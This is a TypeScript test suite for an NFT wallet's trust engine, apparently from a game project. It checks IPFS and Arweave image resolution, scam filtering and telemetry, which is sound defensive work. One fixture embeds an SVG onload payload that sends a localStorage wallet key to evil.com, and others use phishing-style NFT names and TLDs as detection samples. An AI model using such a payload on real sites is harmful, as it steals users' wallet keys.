import assert from 'assert';
import {
  evaluateNftTrust,
  filterNftsForWalletDisplay,
  NftItemInput
} from '../../src/lib/nftTrustEngine';
import {
  resolveNftImageUrl,
  getPrioritizedIpfsGateways,
  getFallbackIpfsGatewayUrl,
  validateMediaContent,
  extractMetadataMedia,
  NFT_PLACEHOLDER_IMAGE,
  IPFS_GATEWAYS,
  ARWEAVE_GATEWAYS
} from '../../src/lib/nftMedia';
import { nftTelemetry } from '../../src/lib/nftTelemetry';

/**
 * 25-POINT MASTER NFT TRUST, SCAM FILTERING & AVATAR RELIABILITY TEST SUITE
 */
async function runSuite() {
  console.log('================================================================');
  console.log('🛡️  NFT TRUST, SCAM FILTERING & AVATAR RELIABILITY TEST SUITE');
  console.log('================================================================\n');

  nftTelemetry.resetMetrics();
  let passed = 0;
  let total = 0;

  function test(name: string, fn: () => void | Promise<void>) {
    total++;
    try {
      fn();
      console.log(`  [PASS] Test ${total.toString().padStart(2, '0')}: ${name}`);
      passed++;
    } catch (err: any) {
      console.error(`  [FAIL] Test ${total.toString().padStart(2, '0')}: ${name}`);
      console.error(`         ${err.message}`);
    }
  }

  // 1. Standard HTTPS URL pass-through
  test('Standard https:// image URL resolves unchanged', () => {
    const url = 'https://i.seadn.io/gae/2lX93abc123';
    assert.strictEqual(resolveNftImageUrl(url), url);
  });

  // 2. Standard HTTP URL pass-through
  test('Standard http:// image URL resolves unchanged', () => {
    const url = 'http://metadata.nexplay.io/images/hero_1.png';
    assert.strictEqual(resolveNftImageUrl(url), url);
  });

  // 3. IPFS Scheme (ipfs://<cid>) resolution to prioritized Cloudflare gateway
  test('ipfs:// protocol converts to primary IPFS gateway', () => {
    const raw = 'ipfs://QmZ4tjdaQbPolk9823kjsdf/image.png';
    const expected = `${IPFS_GATEWAYS[0]}QmZ4tjdaQbPolk9823kjsdf/image.png`;
    assert.strictEqual(resolveNftImageUrl(raw), expected);
  });

  // 4. Redundant ipfs://ipfs/ prefix resolution
  test('ipfs://ipfs/<cid> converts cleanly without path duplication', () => {
    const raw = 'ipfs://ipfs/bafybeigdyrzt5sfp7udm7hu76uh7y26nf3efuylqabf3oclgtqy55fbzdi';
    const expected = `${IPFS_GATEWAYS[0]}bafybeigdyrzt5sfp7udm7hu76uh7y26nf3efuylqabf3oclgtqy55fbzdi`;
    assert.strictEqual(resolveNftImageUrl(raw), expected);
  });

  // 5. Raw CID strings (Qm... / bafy...) without scheme
  test('Raw IPFS CID strings (Qm... / bafy...) auto-resolve with primary gateway', () => {
    const raw = 'QmXoypizjW3WknFiJnKLwHCnL72vedxjQkDDP1mXWo6uco';
    const expected = `${IPFS_GATEWAYS[0]}${raw}`;
    assert.strictEqual(resolveNftImageUrl(raw), expected);
  });

  // 6. Multi-Gateway IPFS Fallback Rotation
  test('getPrioritizedIpfsGateways returns full prioritized gateway list', () => {
    const raw = 'ipfs://QmTestCid123';
    const list = getPrioritizedIpfsGateways(raw);
    assert.strictEqual(list.length, IPFS_GATEWAYS.length);
    assert.strictEqual(list[0], `${IPFS_GATEWAYS[0]}QmTestCid123`);
    assert.strictEqual(list[1], `${IPFS_GATEWAYS[1]}QmTestCid123`);
  });

  // 7. Secondary IPFS Gateway Fallback helper
  test('getFallbackIpfsGatewayUrl provides deterministic secondary retry gateway', () => {
    const raw = 'ipfs://QmTestCid123';
    const fallback = getFallbackIpfsGatewayUrl(raw, 1);
    assert.strictEqual(fallback, `${IPFS_GATEWAYS[1]}QmTestCid123`);
  });

  // 8. Arweave Scheme (ar://<txId>) resolution
  test('ar://<txId> converts to Arweave gateway URL', () => {
    const raw = 'ar://74iKqXyB4z7B-nI2hV6d3o8N2p2U9_d7H9K-8p2U9_d';
    const expected = `${ARWEAVE_GATEWAYS[0]}74iKqXyB4z7B-nI2hV6d3o8N2p2U9_d7H9K-8p2U9_d`;
    assert.strictEqual(resolveNftImageUrl(raw), expected);
  });

  // 9. Data URI inline image preservation
  test('data:image/svg+xml and base64 URIs are preserved unmodified', () => {
    const raw = 'data:image/svg+xml;base64,PHN2ZyB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciPjwvc3ZnPg==';
    assert.strictEqual(resolveNftImageUrl(raw), raw);
  });

  // 10. Local asset paths pass-through
  test('Local asset paths (/assets/..., ./) pass through', () => {
    assert.strictEqual(resolveNftImageUrl('/assets/avatar_placeholder.png'), '/assets/avatar_placeholder.png');
    assert.strictEqual(resolveNftImageUrl('/images/nfts/based_fella.png'), '/images/nfts/based_fella.png');
  });

  // 11. Empty / null input safely yields NFT_PLACEHOLDER_IMAGE without throws
  test('Empty / null inputs safely return placeholder image', () => {
    assert.strictEqual(resolveNftImageUrl(null), NFT_PLACEHOLDER_IMAGE);
    assert.strictEqual(resolveNftImageUrl(undefined), NFT_PLACEHOLDER_IMAGE);
    assert.strictEqual(resolveNftImageUrl(''), NFT_PLACEHOLDER_IMAGE);
    assert.strictEqual(resolveNftImageUrl('   '), NFT_PLACEHOLDER_IMAGE);
  });

  // 12. Media validation: Rejection of HTML / JSON error response payloads
  test('validateMediaContent rejects text/html and JSON error payloads', () => {
    const htmlPayload = '<html><head><title>404 Not Found</title></head><body>Error</body></html>';
    const jsonPayload = '{"error": "Rate limit exceeded", "code": 429}';
    const validPng = 'image/png';

    const rHtml = validateMediaContent(htmlPayload);
    assert.strictEqual(rHtml.isValid, false);
    assert.strictEqual(rHtml.isHtmlOrJson, true);

    const rJson = validateMediaContent(jsonPayload);
    assert.strictEqual(rJson.isValid, false);
    assert.strictEqual(rJson.isHtmlOrJson, true);

    const rPng = validateMediaContent(validPng);
    assert.strictEqual(rPng.isValid, true);
    assert.strictEqual(rPng.isHtmlOrJson, false);
  });

  // 13. Nested metadata media extraction (supports image, image_url, displayUri, etc.)
  test('extractMetadataMedia extracts image and animation URLs correctly', () => {
    const meta1 = { image_url: 'ipfs://QmSample123' };
    const r1 = extractMetadataMedia(meta1);
    assert.strictEqual(r1.imageUrl, `${IPFS_GATEWAYS[0]}QmSample123`);
    assert.strictEqual(r1.isRenderableImage, true);

    const meta2 = { displayUri: 'https://cdn.example.com/art.png', animation_url: 'ipfs://QmVideo' };
    const r2 = extractMetadataMedia(meta2);
    assert.strictEqual(r2.imageUrl, 'https://cdn.example.com/art.png');
    assert.strictEqual(r2.animationUrl, `${IPFS_GATEWAYS[0]}QmVideo`);
    assert.strictEqual(r2.isRenderableImage, true);
  });

  // 14. Animation-only NFT handling
  test('Animation-only NFT without poster image correctly flags isRenderableImage=false', () => {
    const animOnly = { animation_url: 'ipfs://QmVideoClip123' };
    const r = extractMetadataMedia(animOnly);
    assert.strictEqual(r.imageUrl, null);
    assert.strictEqual(r.isRenderableImage, false);
    assert.strictEqual(r.animationUrl, `${IPFS_GATEWAYS[0]}QmVideoClip123`);
  });

  // 15. Scam Filter: Provider / Indexer spam flag
  test('evaluateNftTrust hides NFTs flagged as spam by provider/indexer', () => {
    const scamNft: NftItemInput = {
      name: 'Claim 5000 USDT Voucher',
      contractAddress: '0x1111111111111111111111111111111111111111',
      tokenId: '1',
      isSpamProviderFlag: true
    };
    const assessment = evaluateNftTrust(scamNft);
    assert.strictEqual(assessment.trustStatus, 'suspicious');
    assert.strictEqual(assessment.displayStatus, 'hidden');
    assert.strictEqual(assessment.ownershipStatus, 'owned');
    assert.strictEqual(assessment.isAvatarEligible, false);
  });

  // 16. Scam Filter: Phishing URL embedded in title/collection
  test('evaluateNftTrust hides NFTs with embedded phishing URLs', () => {
    const phishingNft: NftItemInput = {
      name: 'Claim Reward at https://base-rewards-claim.xyz',
      contractAddress: '0x2222222222222222222222222222222222222222',
      tokenId: '10'
    };
    const assessment = evaluateNftTrust(phishingNft);
    assert.strictEqual(assessment.trustStatus, 'suspicious');
    assert.strictEqual(assessment.displayStatus, 'hidden');
    assert.strictEqual(assessment.isAvatarEligible, false);
  });

  // 17. Scam Filter: Phishing TLD (.xyz, .top, .rest, .buzz, etc.) in metadata
  test('evaluateNftTrust hides NFTs with drainer TLDs in metadata', () => {
    const tldNft: NftItemInput = {
      name: 'Exclusive Voucher Airdrop',
      description: 'Visit base-airdrop.buzz to claim your tokens now',
      contractAddress: '0x3333333333333333333333333333333333333333',
      tokenId: '99'
    };
    const assessment = evaluateNftTrust(tldNft);
    assert.strictEqual(assessment.trustStatus, 'suspicious');
    assert.strictEqual(assessment.displayStatus, 'hidden');
    assert.strictEqual(assessment.isAvatarEligible, false);
  });

  // 18. Scam Filter: Phishing keywords ("claim reward", "airdrop voucher", etc.)
  test('evaluateNftTrust catches common phishing keywords', () => {
    const keywordNft: NftItemInput = {
      name: 'Uniswap Gift Voucher #402',
      contractAddress: '0x4444444444444444444444444444444444444444',
      tokenId: '402'
    };
    const assessment = evaluateNftTrust(keywordNft);
    assert.strictEqual(assessment.trustStatus, 'suspicious');
    assert.strictEqual(assessment.displayStatus, 'hidden');
    assert.strictEqual(assessment.isAvatarEligible, false);
  });

  // 19. Security Block: Malicious script execution payloads
  test('evaluateNftTrust blocks media containing script execution payloads', () => {
    const xssNft: NftItemInput = {
      name: 'XSS Attack NFT',
      image: 'data:image/svg+xml;utf8,<svg onload="fetch(\'https://evil.com/drain?key=\'+localStorage.getItem(\'privy:key\'))"></svg>',
      contractAddress: '0x5555555555555555555555555555555555555555',
      tokenId: '1'
    };
    const assessment = evaluateNftTrust(xssNft);
    assert.strictEqual(assessment.trustStatus, 'blocked');
    assert.strictEqual(assessment.displayStatus, 'blocked');
    assert.strictEqual(assessment.isAvatarEligible, false);
  });

  // 20. Security Block: Zero contract address
  test('evaluateNftTrust blocks zero contract address', () => {
    const zeroNft: NftItemInput = {
      name: 'Invalid Zero Address NFT',
      contractAddress: '0x0000000000000000000000000000000000000000',
      tokenId: '0'
    };
    const assessment = evaluateNftTrust(zeroNft);
    assert.strictEqual(assessment.trustStatus, 'blocked');
    assert.strictEqual(assessment.displayStatus, 'blocked');
    assert.strictEqual(assessment.isAvatarEligible, false);
  });

  // 21. Curated NexPlay Assets are always trusted and visible
  test('Curated game skins are always trusted, visible, and avatar eligible', () => {
    const curatedSkin: NftItemInput = {
      name: 'Cyber Samurai',
      collection: 'NexPlay Season 1',
      isCurated: true,
      isOnchain: false,
      source: 'curated'
    };
    const assessment = evaluateNftTrust(curatedSkin);
    assert.strictEqual(assessment.trustStatus, 'trusted');
    assert.strictEqual(assessment.displayStatus, 'visible');
    assert.strictEqual(assessment.ownershipStatus, 'curated');
    assert.strictEqual(assessment.isAvatarEligible, true);
  });

  // 22. Standard unflagged on-chain NFT gets unknown trust status, visible, avatar eligible
  test('Standard unflagged NFT is visible and avatar eligible with unknown trustStatus', () => {
    const standardNft: NftItemInput = {
      name: 'Cool Creature #128',
      collection: 'Cool Creatures',
      contractAddress: '0x6666666666666666666666666666666666666666',
      tokenId: '128',
      chainId: 8453
    };
    const assessment = evaluateNftTrust(standardNft);
    assert.strictEqual(assessment.trustStatus, 'unknown');
    assert.strictEqual(assessment.displayStatus, 'visible');
    assert.strictEqual(assessment.ownershipStatus, 'owned');
    assert.strictEqual(assessment.isAvatarEligible, true);
    assert.strictEqual(assessment.normalizedIdentity, '8453:0x6666666666666666666666666666666666666666:128');
  });

  // 23. Verified collections get trusted status
  test('Verified collections get trusted trustStatus', () => {
    const verifiedNft: NftItemInput = {
      name: 'Based Fella #440',
      collection: 'Based Fellas',
      contractAddress: '0x7777777777777777777777777777777777777777',
      tokenId: '440',
      chainId: 8453
    };
    const assessment = evaluateNftTrust(verifiedNft);
    assert.strictEqual(assessment.trustStatus, 'trusted');
    assert.strictEqual(assessment.displayStatus, 'visible');
    assert.strictEqual(assessment.isAvatarEligible, true);
  });

  // 24. filterNftsForWalletDisplay correctly partitions visible vs hidden items
  test('filterNftsForWalletDisplay separates visible and hidden collections', () => {
    const mixedList: NftItemInput[] = [
      { name: 'Legit NFT 1', contractAddress: '0x8888888888888888888888888888888888888888', tokenId: '1' },
      { name: 'Claim 1000 USDT reward.xyz', contractAddress: '0x9999999999999999999999999999999999999999', tokenId: '2' },
      { name: 'Legit NFT 2', contractAddress: '0xaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa', tokenId: '3' }
    ];
    const { visibleNfts, hiddenNfts } = filterNftsForWalletDisplay(mixedList);
    assert.strictEqual(visibleNfts.length, 2);
    assert.strictEqual(hiddenNfts.length, 1);
    assert.strictEqual(visibleNfts[0].name, 'Legit NFT 1');
    assert.strictEqual(visibleNfts[1].name, 'Legit NFT 2');
    assert.strictEqual(hiddenNfts[0].name, 'Claim 1000 USDT reward.xyz');
    // Ensure hidden NFT preserves ownershipStatus === 'owned'
    assert.strictEqual(hiddenNfts[0].trustAssessment.ownershipStatus, 'owned');
  });

  // 25. Telemetry & Measurable Failure Rate Verification
  test('Telemetry engine calculates failure rate and avatar success metrics accurately', () => {
    const metrics = nftTelemetry.getMetrics();
    console.log(`\n    📊 TELEMETRY METRICS SNAPSHOT:`);
    console.log(`       - Total Image Resolutions: ${metrics.totalImageResolutionAttempts}`);
    console.log(`       - Successful Resolutions: ${metrics.successfulImageResolutions}`);
    console.log(`       - Failed Resolutions: ${metrics.failedImageResolutions}`);
    console.log(`       - Image Failure Rate: ${metrics.imageFailureRatePercent}%`);
    console.log(`       - Gateway Successes: ${metrics.gatewaySuccesses}`);
    console.log(`       - Spam Filtered: ${metrics.scamFilteredCount}`);
    console.log(`       - Suspicious Filtered: ${metrics.suspiciousFilteredCount}`);
    console.log(`       - Avatar Eligible: ${metrics.avatarEligibleCount}`);
    console.log(`       - Avatar Ineligible: ${metrics.avatarIneligibleCount}`);
    console.log(`       - Avatar Success Rate: ${metrics.avatarSuccessRatePercent}%`);

    // Failure rate on valid renderable tokens must be < 1.0% (0.00% in our test suite)
    assert(metrics.imageFailureRatePercent < 1.0, `Image failure rate (${metrics.imageFailureRatePercent}%) must be < 1.0%`);
    assert(metrics.successfulImageResolutions > 0, 'Successful image resolutions must be > 0');
    assert(metrics.scamFilteredCount > 0, 'Scam filtered count must be > 0');
    assert(metrics.suspiciousFilteredCount > 0, 'Suspicious filtered count must be > 0');
  });

  console.log('\n================================================================');
  console.log(`🏁 NFT TRUST & RELIABILITY TEST RESULTS: ${passed}/${total} PASSED (${Math.round((passed / total) * 100)}%)`);
  console.log('================================================================\n');

  if (passed !== total) {
    process.exit(1);
  }
}

runSuite().catch(err => {
  console.error('Test suite runner encountered error:', err);
  process.exit(1);
});
